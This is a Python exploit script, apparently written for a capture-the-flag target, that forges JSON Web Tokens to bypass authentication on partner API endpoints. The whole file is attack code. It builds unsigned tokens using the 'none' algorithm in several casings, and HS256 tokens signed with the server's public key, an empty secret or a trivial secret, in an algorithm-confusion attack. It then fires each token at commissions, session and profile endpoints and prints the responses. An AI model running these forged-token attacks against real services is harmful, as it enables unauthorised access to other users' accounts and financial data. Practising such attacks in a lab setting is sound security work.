import json, urllib.request, urllib.error, time, base64, hmac, hashlib, os
BASE="https://55ff1f81eab49bd68d17.ctfbox.net"
D="/tmp/argus_ctf_ferrymoor"
pem=open(D+"/pub.pem","rb").read()
def b64(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def mkalg(alg, sub="PA-3RYPFXUC", secret=None, kid="fm-partner-f", extra=None):
    hdr={"alg":alg,"kid":kid,"typ":"JWT"}
    pl={"exp":9999999999,"iat":1797874486,"scope":"partner","sub":sub}
    if extra: pl.update(extra)
    si=(b64(json.dumps(hdr,separators=(",",":")).encode())+"."+b64(json.dumps(pl,separators=(",",":")).encode())).encode()
    if alg=="none": sig=b""
    elif alg.startswith("HS"):
        dig={"HS256":hashlib.sha256,"HS384":hashlib.sha384,"HS512":hashlib.sha512}[alg]
        sig=hmac.new(secret,si,dig).digest()
    else: sig=b"\x00"*256
    return si.decode()+"."+b64(sig)
toks={
 "none":mkalg("none"),
 "none_upper":mkalg("NONE"),
 "None_cap":mkalg("None"),
 "HS256_pem":mkalg("HS256",secret=pem),
 "HS256_pem_nonl":mkalg("HS256",secret=b"".join(l for l in pem.splitlines() if not l.startswith(b"-----"))),
 "HS256_n_json":mkalg("HS256",secret=b"n"),
 "HS256_empty":mkalg("HS256",secret=b""),
}
def req(path,token):
    h={"Accept":"application/json","User-Agent":"argus/1.0","Authorization":"Bearer "+token}
    r=urllib.request.Request(BASE+path,headers=h,method="GET")
    try:
        with urllib.request.urlopen(r,timeout=30) as resp: return resp.status,resp.read().decode()
    except urllib.error.HTTPError as e: return e.code,e.read().decode()
    except Exception as e: return -1,str(e)
# test on v1 commissions (target endpoint) and v1 session
for name,t in toks.items():
    for path in ["/api/partner/v1/commissions?partner=PA-3RYPFXUC","/api/partner/v1/session","/api/partner/v2/profile"]:
        s,b=req(path,t)
        print(f"{name:16s} {path.split('?')[0]:32s} -> {s} {b[:110]}")
    time.sleep(0.4)
